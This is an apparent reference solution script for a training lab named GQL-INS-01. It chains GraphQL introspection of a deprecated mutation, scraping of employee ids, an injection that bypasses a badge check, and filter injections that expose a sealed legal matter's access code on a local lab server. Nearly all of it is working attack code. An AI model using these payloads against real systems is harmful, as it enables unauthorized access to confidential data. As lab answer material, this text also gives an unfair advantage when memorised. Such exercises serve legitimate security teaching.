#!/usr/bin/env python3
"""GQL-INS-01 reference solution: a deprecated mutation to a sealed legal matter.

1. GraphQL introspection, with deprecated fields: Mutation.issueReviewerPass(reviewer, badge), kept for the
   e-discovery desktop client, issues reviewer day passes to the General Counsel and the commercial lawyers;
   Query.reviewQueue(pass, matter) lists a reviewer's matters, without sealed ones.
2. Page: /departments?code=LEGAL lists Legal and Compliance, with each member's employee id and title.
3. GraphQL, authentication bypass: the badge is pasted into the reviewer lookup, so x' or '1'='1 issues the
   General Counsel's pass without the badge.
4. GraphQL, data extraction: the matter filter is pasted into the predicate that keeps sealed matters out;
   ') or ('1'='1 brings them back, with the access code of the sealed Project Halcyon matter.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "GQL-INS-01"
USERNAME = "jordan.reyes"
MATTER = "Project Halcyon"
MUTATIONS = ("{ __schema { mutationType { fields(includeDeprecated: true) { name description isDeprecated "
             "deprecationReason args { name } } } queryType { fields { name description args { name } } } } }")
ISSUE = ("mutation ($reviewer: ID!, $badge: String!) { issueReviewerPass(reviewer: $reviewer, badge: $badge) "
         "{ pass reviewer name role expires } }")
QUEUE = ("query ($pass: String!, $matter: String) { reviewQueue(pass: $pass, matter: $matter) "
         "{ matter title status due sealed accessCode } }")
FILTERS = ("') or ('1'='1", "')] | //matter[('1'='1")


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    """A bearer token for GraphQL, a cookie session for the portal pages."""

    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.pages = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.api = urllib.request.build_opener()
        self.calls = 0

    def http(self, method, path, body=None, headers=None, page=False):
        req = urllib.request.Request(self.base + path, data=body.encode("utf-8") if body is not None else None,
                                     method=method, headers=headers or {})
        self.calls += 1
        try:
            with (self.pages if page else self.api).open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def graphql(self, query, variables=None):
        status, text = self.http("POST", "/graphql", json.dumps({"query": query, "variables": variables or {}}),
                                 {"Content-Type": "application/json", "Authorization": f"Bearer {self.token}"})
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/graphql did not answer JSON (HTTP {status})")


def error_text(reply):
    return "; ".join(e.get("message", "") for e in reply.get("errors") or []) or "no data"


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)
    status, text = c.http("POST", "/api/auth/token",
                          f"<tokenRequest><username>{USERNAME}</username><password>{html.escape(args.password)}"
                          "</password></tokenRequest>", {"Content-Type": "application/xml"})
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    c.token = token.group(1)

    # Step 1 (GraphQL): the deprecated mutation and the queue it opens.
    schema = (c.graphql(MUTATIONS).get("data") or {}).get("__schema") or {}
    mutations = {f["name"]: f for f in (schema.get("mutationType") or {}).get("fields") or []}
    queries = {f["name"]: f for f in (schema.get("queryType") or {}).get("fields") or []}
    issue = mutations.get("issueReviewerPass")
    if not issue or not issue["isDeprecated"] or "reviewQueue" not in queries:
        finish(False, reason="introspection shows no deprecated issueReviewerPass and reviewQueue")
    log(f"issueReviewerPass({', '.join(a['name'] for a in issue['args'])}), deprecated: {issue['deprecationReason']}")
    log(f"issued to: {issue['description']}")
    roles = [role for role in ("General Counsel", "Commercial Lawyer") if role.lower() in issue["description"].lower()]

    # Step 2 (page): sign in and read the Legal and Compliance department page.
    status, text = c.http("GET", "/login", page=True)
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"username": USERNAME, "password": args.password, "csrf_token": csrf.group(1)})
    c.http("POST", "/login", form, {"Content-Type": "application/x-www-form-urlencoded"}, page=True)
    status, page = c.http("GET", "/departments?code=LEGAL", page=True)
    members = [(eid, html.unescape(name), html.unescape(title)) for eid, name, title in re.findall(
        r'<a href="/employees/(E\d{4})">([^<]+)</a>\s*<span class="muted">([^<]*)</span>', page)]
    if status != 200 or not members:
        finish(False, reason=f"no members on /departments?code=LEGAL (HTTP {status})")
    reviewers = [m for role in roles for m in members if m[2].lower() == role.lower()]
    log(f"Legal and Compliance: {members}; reviewers: {reviewers}")
    if not reviewers:
        finish(False, reason="no matter reviewer on the Legal and Compliance page")

    # Steps 3 and 4 (GraphQL): a pass without the badge, then a matter filter that keeps nothing out.
    for eid, name, role in reviewers:
        reply = c.graphql(ISSUE, {"reviewer": eid, "badge": "x' or '1'='1"})
        issued = (reply.get("data") or {}).get("issueReviewerPass")
        if not issued:
            finish(False, reason=f"no pass for {name} without the badge: {error_text(reply)}")
        log(f"pass for {issued['name']} ({issued['role']}): {issued['pass']}")
        for matter in FILTERS:
            reply = c.graphql(QUEUE, {"pass": issued["pass"], "matter": matter})
            items = (reply.get("data") or {}).get("reviewQueue")
            if items is None:
                finish(False, reason=f"the review queue refused the filter {matter!r}: {error_text(reply)}")
            log(f"filter {matter!r}: {[(i['matter'], i['sealed']) for i in items]}")
            for item in items:
                if item["sealed"] and MATTER.lower() in item["title"].lower():
                    log(f"{c.calls} requests")
                    finish(True, reviewer=eid, matter=item["matter"], title=item["title"],
                           access_code=item["accessCode"])
    finish(False, reason=f"no sealed {MATTER} matter in any reviewer's queue")


if __name__ == "__main__":
    main()
